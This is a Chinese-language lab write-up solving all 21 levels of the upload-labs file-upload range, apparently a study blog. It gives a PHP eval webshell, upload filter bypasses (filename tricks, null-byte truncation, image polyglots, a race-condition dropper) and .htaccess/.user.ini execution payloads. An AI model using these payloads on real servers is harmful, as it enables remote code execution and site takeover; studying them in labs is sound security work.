---
title: upload-labs 文件上传靶场
categories:
  - 2026极客
  - Web
tags:
  - 文件上传
  - upload-labs
  - 靶场
description: web 靶场
abbrlink: baaddb3f
date: 2026-12-31 18:45:00
---

<!-- more -->

## 1. 前置：一句话木马

- webshell：能在服务器上执行命令的代码
- 最简 PHP 一句话：`<?php @eval($_POST['cmd']); ?>`
- `<?php ... ?>`：PHP 代码标签，服务器把标签内内容交给 PHP 解析
- `$_POST['cmd']`：接收 POST 参数 `cmd`
- `eval()`：把参数字符串当 PHP 代码执行，是核心
- `@`：错误抑制，减少报错暴露
- 用法：上传后访问木马路径，POST `cmd=system('whoami');`

## 2. 前端校验与 MIME

### 前端后缀校验（Pass 1）

- 源码只在前端 JS 校验扩展名，后端没有校验

```javascript
function checkFile() {
    var file = document.getElementsByName('upload_file')[0].value;
    if (file == null || file == "") {
        alert("请选择要上传的文件!");
        return false;
    }
    // 定义允许上传的文件类型
    var allow_ext = ".jpg|.png|.gif";
    // 提取上传文件的类型
    var ext_name = file.substring(file.lastIndexOf("."));
    // 判断上传文件类型是否允许上传
    if (allow_ext.indexOf(ext_name + "|") == -1) {
        alert("该文件不允许上传，请上传.jpg|.png|.gif类型的文件,当前文件类型为：" + ext_name);
        return false;
    }
}
```

- 写完木马后被本机杀软拦截，先恢复或加白名单
- 直接传 `.php` 被前端拦截；把文件先改成 `.jpg` 再上传，抓包把文件名改回 `.php`
- Burp 里若文件内容丢失，要手动补回 `<?php ... ?>`，放在两个回车换行后、下一个 boundary 之前
- 访问上传后的木马路径，POST `cmd=system('dir');` 执行

### MIME 类型校验（Pass 2）

- 后端只检查 `$_FILES['upload_file']['type']`，即请求里的 `Content-Type`，由客户端控制

```php
if (($_FILES['upload_file']['type'] == 'image/jpeg') ||
    ($_FILES['upload_file']['type'] == 'image/png') ||
    ($_FILES['upload_file']['type'] == 'image/gif')) {
    $temp_file = $_FILES['upload_file']['tmp_name'];
    $img_path = UPLOAD_PATH . '/' . $_FILES['upload_file']['name'];
    if (move_uploaded_file($temp_file, $img_path)) {
        $is_upload = true;
    }
} else {
    $msg = '文件类型不正确，请重新上传！';
}
```

- 直接传 `shell.php` 时 `Content-Type` 是 `application/octet-stream`，被拦截
- Burp 改包：`filename="shell.php"` 不变，把文件 part 的 `Content-Type` 改为 `image/jpeg`
- 常见图片 MIME：

| 后缀 | Content-Type |
| --- | --- |
| `.jpg` / `.jpeg` | `image/jpeg` |
| `.png` | `image/png` |
| `.gif` | `image/gif` |
| `.bmp` | `image/bmp` |
| `.webp` | `image/webp` |
| `.svg` | `image/svg+xml` |

## 3. 黑名单绕过

### 特殊后缀（Pass 3）

- 黑名单只有 `.asp`、`.aspx`、`.php`、`.jsp` 四种，未覆盖 Apache/PHP 可解析的其他后缀
- 可用替代后缀：`phtml`、`php2`、`php4`、`php5`、`pht`、`phar`

```php
$deny_ext = array('.asp', '.aspx', '.php', '.jsp');
$file_name = trim($_FILES['upload_file']['name']);
$file_name = deldot($file_name);
$file_ext = strrchr($file_name, '.');
$file_ext = strtolower($file_ext);
$file_ext = str_replace('.', '', $file_ext);
$file_ext = trim($file_ext);
if (!in_array($file_ext, $deny_ext)) {
    $temp_file = $_FILES['upload_file']['tmp_name'];
    $img_path = UPLOAD_PATH.'/'.date("YmdHis").rand(1000, 9999).'.'.$file_ext;
    if (move_uploaded_file($temp_file, $img_path)) {
        $is_upload = true;
    }
}
```

- 其它常见变形：末尾空格 `shell.php `、末尾点 `shell.php.`、大小写 `shell.PHP`、`::$DATA`（Windows NTFS 备用数据流）
- 保存名是“时间戳 + 随机数”，页面里看不到路径，去 Network 的响应里找实际文件名
- 传 `phtml` 后访问无法执行：PHPStudy 的 Apache 默认只解析 `.php`，需要在 `httpd.conf` 里把 `phtml` 等后缀加入 PHP 解析规则

### .htaccess 与点空格（Pass 4）

- 黑名单补全了常见可解析后缀，但没有补 `.htaccess`
- 先上传 `.htaccess`，写 `AddType application/x-httpd-php .jpg`，准备把 `shell.jpg` 当 PHP 执行；本地未生效，怀疑环境是 FastCGI/mod_fcgid 模式，`AddType` 没起作用
- 转看源码过滤逻辑：

```php
$file_name = trim($_FILES['upload_file']['name']);
$file_name = deldot($file_name);              // 从右往左去掉末尾的点
$file_ext = strrchr($file_name, '.');         // 取最后一个点及其后面
$file_ext = strtolower($file_ext);
$file_ext = str_ireplace('::$DATA', '', $file_ext);
$file_ext = trim($file_ext);
if (!in_array($file_ext, $deny_ext)) {
    $temp_file = $_FILES['upload_file']['tmp_name'];
    $img_path = UPLOAD_PATH.'/'.$file_name;
    if (move_uploaded_file($temp_file, $img_path)) {
        $is_upload = true;
    }
}
```

- 过滤只做一次：先 `trim`、`deldot`，再取后缀；构造 `shell.php. .`
- `deldot` 去掉最后一个点得到 `shell.php. `；`strrchr` 取到 `. `，`trim` 后是 `.`，不在黑名单
- Windows 不允许文件名以点或空格结尾，落盘时自动去掉 `. `，最终变成 `shell.php`
- Windows 下直接重命名或 `ren` 也会自动改回去，只能用 Burp 拦截 POST 包改 `filename`
- 用浏览器 Network 的 Copy as fetch 改包会出现“文件写入但内容丢失、无法执行”：fetch 按文本处理，二进制内容会丢，文件上传改包还是用 Burp

### 复现点空格（Pass 5）

- 黑名单增加了 `.htaccess`
- 点空格绕过仍然存在，`shell.php. .` Burp 改包直接通过

### 大小写绕过（Pass 6）

- 源码截图：

![Pass 6 源码](pass06-source.png)

- 保存名被强制改成“时间戳 + 随机数 + 后缀”，点包裹法失效
- 但源码删掉了 `strtolower()`，黑名单只覆盖部分大小写组合，用黑名单里没有的写法（如 `.PHP`）绕过

```php
$file_name = $_FILES['upload_file']['name'];
$file_name = deldot($file_name);
$file_ext = strrchr($file_name, '.');
// 没有 strtolower($file_ext)
$file_ext = str_ireplace('::$DATA', '', $file_ext);
$file_ext = trim($file_ext);
if (!in_array($file_ext, $deny_ext)) {
    $img_path = UPLOAD_PATH.'/'.date("YmdHis").rand(1000, 9999).$file_ext;
    if (move_uploaded_file($temp_file, $img_path)) {
        $is_upload = true;
    }
}
```

- 上传成功，保存名被重命名，到 Network 响应里找文件名
- 首次访问返回 500，本地 Apache 对大小写后缀解析异常；改用 Nginx 后执行成功

### 末尾空格（Pass 7）

- 源码截图：

![Pass 7 源码](pass07-source.png)

- 少了 `trim()`，后缀取到的是带末尾空格的 `.php `，不在黑名单
- Burp 改包，把 `filename` 改成 `shell.php `（末尾一个空格）
- Windows 保存时去掉末尾空格，落盘 `shell.php`，访问执行

### 末尾点（Pass 8）

- 源码截图：

![Pass 8 源码](pass08-source.png)

- 少了 `deldot()`，`strrchr($file_name, '.')` 对 `shell.php.` 取到最后一个点，后缀为 `.`，不在黑名单
- Windows 保存时去掉末尾点，落盘 `shell.php`，访问执行

### NTFS 备用数据流（Pass 9）

- 源码截图：

![Pass 9 源码](pass09-source.png)

- 少了 `str_ireplace('::$DATA', '', $file_ext)`，`shell.php::$DATA` 的后缀 `.php::$DATA` 不在黑名单
- Windows 下 `::$DATA` 是默认数据流标记，落盘时自动去掉，文件变成 `shell.php`
- 备用数据流（ADS）：一个文件可附加多个数据流，主数据流是正常打开看到的内容，`文件名:流名:$DATA` 访问额外流，`::$DATA` 指默认流
- Windows 重命名不允许带 `:`，用 Burp 改包

### 点空格组合（Pass 10）

- 源码截图：

![Pass 10 源码](pass10-source.png)

- 过滤逻辑与 Pass 4 基本一致，只检测一次
- 用 `shell.php. .`：`deldot` 去末尾点、`strrchr` 取 `. `、`trim` 得 `.`，绕过黑名单；Windows 落盘去掉 `. ` 得到 `shell.php`

### 双写绕过（Pass 11）

- 源码截图：

![Pass 11 源码](pass11-source.png)

- 后缀转小写后用 `str_ireplace($deny_ext, "", $file_ext)` 删除黑名单词，只替换一次、不递归检查
- 传 `shell.pphphp`：`.pphphp` 里的 `php` 被删掉一次后变成 `.php`，`in_array` 查的是替换结果，放行

```php
$deny_ext = array("php", "php5", "php4", "php3", "php2", "html", "htm", "phtml", "pht", ...);
$file_ext = strrchr($file_name, '.');
$file_ext = strtolower($file_ext);
$file_ext = str_ireplace($deny_ext, "", $file_ext);
if (!in_array($file_ext, $deny_ext)) {
    $img_path = UPLOAD_PATH.'/'.$file_name;
    if (move_uploaded_file($temp_file, $img_path)) {
        $is_upload = true;
    }
}
```

## 4. 白名单与路径截断

### GET 00 截断（Pass 12）

- 源码截图：

![Pass 12 源码](pass12-source.png)

- 白名单只允许 `jpg/png/gif`，改后缀行不通；但保存路径的 `save_path` 来自 GET，可控

```php
$ext_arr = array('jpg', 'png', 'gif');
$file_ext = substr($_FILES['upload_file']['name'], strrpos($_FILES['upload_file']['name'], ".") + 1);
if (in_array($file_ext, $ext_arr)) {
    $temp_file = $_FILES['upload_file']['tmp_name'];
    $img_path = $_GET['save_path']."/".rand(10, 99).date("YmdHis").".".$file_ext;
    if (move_uploaded_file($temp_file, $img_path)) {
        $is_upload = true;
    }
}
```

- 拼接后路径是 `save_path/随机数+时间.jpg`；让 `save_path` 以 `.php%00` 结尾
- GET 里的 `%00` 会被 URL 解码成空字节 `\0`，`move_uploaded_file` 在 `\0` 处截断，实际保存为 `.php`
- 空字节截断只在 PHP < 5.3.4 生效；本地 PHP 版本高，降级低版本 PHP 测试
- 上传文件本身用 `.jpg` 通过白名单，请求里改 `save_path=../upload/shell.php%00`（按实际上传目录调整）

### POST 00 截断（Pass 13）

- 源码截图：

![Pass 13 源码](pass13-source.png)

- 与上一关相同，只是 `save_path` 从 GET 变成 POST
- 这里是 `multipart/form-data` 字段，PHP 不会对字段值做 URL 解码：写 `%00` 只是三个普通字符
- Burp 先改 `save_path=../upload/shell.php`，再切 Hex 视图，在 `p` 后右键 Insert byte 插入 `00`
- 发包后路径在 `\0` 处截断，写入 `shell.php`

## 5. 文件头与图片检测

### 文件头检测（Pass 14）

- 源码截图：

![Pass 14 源码](pass14-source.png)

```php
function getReailFileType($filename){
    $file = fopen($filename, "rb");
    $bin = fread($file, 2); // 只读2字节
    fclose($file);
    $strInfo = @unpack("C2chars", $bin);
    $typeCode = intval($strInfo['chars1'].$strInfo['chars2']);
    $fileType = '';
    switch($typeCode){
        case 255216: $fileType = 'jpg'; break; // FF D8
        case 13780:  $fileType = 'png'; break; // 89 50
        case 7173:   $fileType = 'gif'; break; // 47 49
        default:     $fileType = 'unknown';
    }
    return $fileType;
}
```

- 只读前 2 字节按魔数判断类型，后面内容完全不检查
- 伪造方法：手写前两字节再加木马，存成 `shell.jpg`；或真实图片末尾直接追加 `<?php ... ?>`
- 图片马：图片解析器读到结束标志（JPG 为 `FF D9`）就停止，PHP 引擎会扫描整个文件，尾部代码仍会执行
- 制作方法：
  - 手动：`FF D8 ... FF D9 <?php @eval($_POST['cmd']); ?>`
  - 命令行：`copy /b cat.jpg + shell.php shell.jpg`（二进制拼接）
- 直接访问图片马只会当图片输出，要配合文件包含漏洞（`include`）交给 PHP 执行
- 试过用 `.htaccess` 加载图片马：该关同样检查 `.htaccess` 的文件头，传不上去
- 踩坑：拼接后的文件被识别成 png、后缀被改名；打开 `shell.jpg` 发现尾部木马被破坏，手动补齐后执行成功

### getimagesize（Pass 15）

- 源码截图：

![Pass 15 源码](pass15-source.png)

```php
function isImage($filename){
    $types = '.jpeg|.png|.gif';
    if (file_exists($filename)) {
        $info = getimagesize($filename);
        $ext = image_type_to_extension($info[2]);
        if (stripos($types, $ext) >= 0) {
            return $ext;
        } else {
            return false;
        }
    } else {
        return false;
    }
}
```

- `getimagesize()` 检查完整图片格式，不再只看前两字节；伪造两个字节不够，需要真实图片结构
- 用上一关的真实图片马（合法图片 + 尾部代码）通过，再配合文件包含执行

### exif_imagetype（Pass 16）

- 源码截图：

![Pass 16 源码](pass16-source.png)

- 用 `exif_imagetype()` 读文件头并返回图片类型常量，比 `getimagesize()` 更轻量，不同格式读取的字节长度不同
- 仍需伪造对应格式的图片头，或用真实图片马
- 函数依赖 PHP 的 `exif` 扩展；本地切换到 PHP 5.6.9 并开启 exif 后测试
- 上传真实图片马，配合文件包含执行

### 二次渲染（Pass 17）

- 源码截图：

![Pass 17 源码](pass17-source.png)

- 先要求后缀与 MIME 同时匹配：`jpg` 对应 `image/jpeg`，`png` 对应 `image/png`，`gif` 对应 `image/gif`
- 上传后用 `imagecreatefromjpeg/png/gif` 读像素并重新生成图片，尾部追加的 PHP 代码会被丢弃
- 绕过点在“重新编码后仍原样保留的字节区域”：
  - GIF：木马写进全局颜色表（RGB 数据合法区）；1×1 GIF 重渲染后完全一致只是巧合，颜色表太小放不下木马，需换大图
  - GIF 全局颜色表总字节数必须是 3 的倍数（每组 RGB 三字节），不足要填充
  - 用脚本把木马转成带空格的十六进制方便写入：

```python
payload = '<?php @eval($_POST["cmd"]); ?>'
hex_str = payload.encode('utf-8').hex()
hex_with_space = ' '.join([hex_str[i:i+2] for i in range(0, len(hex_str), 2)])
print(hex_with_space)
```

- JPG：在未被重新编码改变的区域原地覆盖写入，不增删字节，保持文件总长度不变
- PNG：分块存储，每块带 CRC 校验；直接改块内数据后 CRC 对不上会被丢弃，需要同步重算 CRC
- 上传后用文件包含执行

## 6. 条件竞争与重命名

### 条件竞争（Pass 18）

- 源码截图：

![Pass 18 源码](pass18-source.png)

- 逻辑：先 `move_uploaded_file` 把文件放到 `upload/原名`，之后才检查后缀；后缀不合法才 `unlink` 删除

```php
$upload_file = UPLOAD_PATH . '/' . $file_name;
if (move_uploaded_file($temp_file, $upload_file)) {
    if (in_array($file_ext, $ext_arr)) {
        $img_path = UPLOAD_PATH . '/' . rand(10, 99) . date("YmdHis") . ".jpg";
        rename($upload_file, $img_path);
        $is_upload = true;
    } else {
        $msg = "只允许上传.jpg|.png|.gif类型文件！";
        unlink($upload_file);
    }
}
```

- 上传和删除之间有窗口期，可以趁文件存在时访问它
- 传 `con.php`，内容是用 `fopen`/`fputs` 生成 `shell.php`：

```php
<?php
fputs(fopen('shell.php', 'w'), '<?php @eval($_POST["cmd"]); ?>');
?>
```

- 并发：Burp Intruder 选 Null payloads 持续上传 `con.php`；同时浏览器持续访问 `upload/con.php`
- 一旦在删除前访问到，`con.php` 被 PHP 执行生成 `shell.php`；这是服务器自己写的文件，绕过上传检测

### 重命名与多后缀（Pass 19）

- 源码截图：

![Pass 19 源码](pass19-source.png)

- `MyUpload` 类里 `renameFile()` 用随机 8 位字母重命名，但只保留最后一个点后面的后缀拼上去

```php
$extension = strrchr($this->cls_filename, ".");
$this->cls_file_rename_to .= $extension;
rename($this->cls_upload_dir . $this->cls_filename,
       $this->cls_upload_dir . $this->cls_file_rename);
```

- `upload()` 里先 `move_uploaded_file` 保存原文件，再调用 `renameFile()`，原文件名存在短暂窗口
- 构造 `shell.php.7z`：改名后后缀是 `.7z`；不少 Apache 配置下不认识的 `.7z` 会继续匹配文件名里前面的 `.php`，仍交给 PHP 解析
- 上传后访问原文件名或重命名后的文件，是否能执行取决于 Apache 对多后缀的解析配置

### pathinfo 与末尾点（Pass 20）

- 源码截图：

![Pass 20 源码](pass20-source.png)

- 文件名改从 POST 的 `save_name` 取，用 `pathinfo($file_name, PATHINFO_EXTENSION)` 取后缀（不带点）再查黑名单

```php
$file_name = $_POST['save_name'];
$file_ext = pathinfo($file_name, PATHINFO_EXTENSION);
if (!in_array($file_ext, $deny_ext)) {
    $img_path = UPLOAD_PATH . '/' . $file_name;
    if (move_uploaded_file($temp_file, $img_path)) {
        $is_upload = true;
    }
}
```

- 传 `save_name=shell.php.`，`pathinfo` 取到空后缀，不在黑名单；Windows 落盘时去掉末尾点得到 `shell.php`
- Burp 改 `save_name` 发包

### 数组绕过（Pass 21）

- 源码截图：

![Pass 21 源码](pass21-source.png)

- 后缀先转小写并按 `.` 分割成数组，取最后一个元素做白名单检查；最终文件名用 `reset($file) . '.' . $file[count($file) - 1]` 拼接

```php
if (!is_array($file)) {
    $file = explode('.', strtolower($file));
}
$ext = end($file);
if (!in_array($ext, array('jpg', 'png', 'gif'))) {
    $msg = "禁止上传该后缀文件!";
} else {
    $file_name = reset($file) . '.' . $file[count($file) - 1];
    $img_path = UPLOAD_PATH . '/' . $file_name;
    move_uploaded_file($temp_file, $img_path);
}
```

- `save_name` 传数组，下标为 0 和 2：`save_name[0]=shell.php`、`save_name[2]=jpg`
- `end($file)` 取到 `jpg`，通过白名单；`count($file)=2`，`$file[count($file) - 1]` 即 `$file[1]` 不存在，得到 NULL
- 拼接结果 `shell.php.`，Windows 去掉末尾点落盘为 `shell.php`；Burp 里把 `save_name` 改成数组并补下标 2

## 7. 附：.htaccess 与 .user.ini

### .htaccess

- Apache 目录级配置文件，放入目录即生效、无需重启；文件名以点开头、无后缀
- 前提：Apache 且 `AllowOverride` 允许 `FileInfo`/`Options`；`php_value` 需要 mod_php，PHP-FPM/CGI 下常失效
- 指定后缀按 PHP 解析：

```apache
AddType application/x-httpd-php .jpg
AddHandler application/x-httpd-php .jpg .png .gif
SetHandler application/x-httpd-php
```

- 自动包含文件（图片马）：

```apache
php_value auto_prepend_file "shell.jpg"
php_value auto_append_file "shell.jpg"
```

- 配合 `php://filter` 让上传内容不含 `<?php` 字面量：`shell.jpg` 里只放 base64 编码后的 PHP 代码

```apache
php_value auto_append_file "php://filter/convert.base64-decode/resource=shell.jpg"
```

- `data://` 内联执行（需要 `allow_url_include=On`，较少见）：

```apache
php_value auto_append_file "data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8+"
```

- URL 重写（需要 mod_rewrite）：

```apache
RewriteEngine On
RewriteRule ^test\.jpg$ shell.php [L]
```

### .user.ini

- PHP 引擎级配置，适用于 PHP-FPM/CGI；依赖 `user_ini.filename` 开启，默认有 300 秒缓存，重启服务可立即生效
- 需要同目录下有正常 `.php` 文件被访问时才会触发

```ini
auto_prepend_file=shell.jpg
```

```ini
auto_prepend_file=php://filter/convert.base64-decode/resource=shell.jpg
```

### 对比与失效条件

| 特性 | .htaccess | .user.ini |
| --- | --- | --- |
| 所属 | Apache Web 服务器 | PHP 引擎 |
| 常用 payload | `AddType application/x-httpd-php .jpg` | `auto_prepend_file=shell.jpg` |
| 触发方式 | mod_php 下直接访问图片马即可执行 | 访问同目录下的正常 PHP 文件触发 |
| 生效延迟 | 立即生效 | 默认 300 秒缓存（可重启服务） |
| 环境限制 | Apache，且 AllowOverride 允许 | PHP CGI/FastCGI 模式 |

- `AllowOverride None`：`.htaccess` 完全不生效
- PHP-FPM/CGI 下 `.htaccess` 的 `php_value` / `php_flag` 通常不生效
- 上传点禁止 `.htaccess` / `.user.ini` 时第一步就被拦
- `php://filter` 被禁用，或 `allow_url_include=Off` 时 base64 流 / `data://` 失效
- WAF 扫描文件内容里的 `<?php`：普通图片马会被拦，改用 base64 内容绕过字面量检测
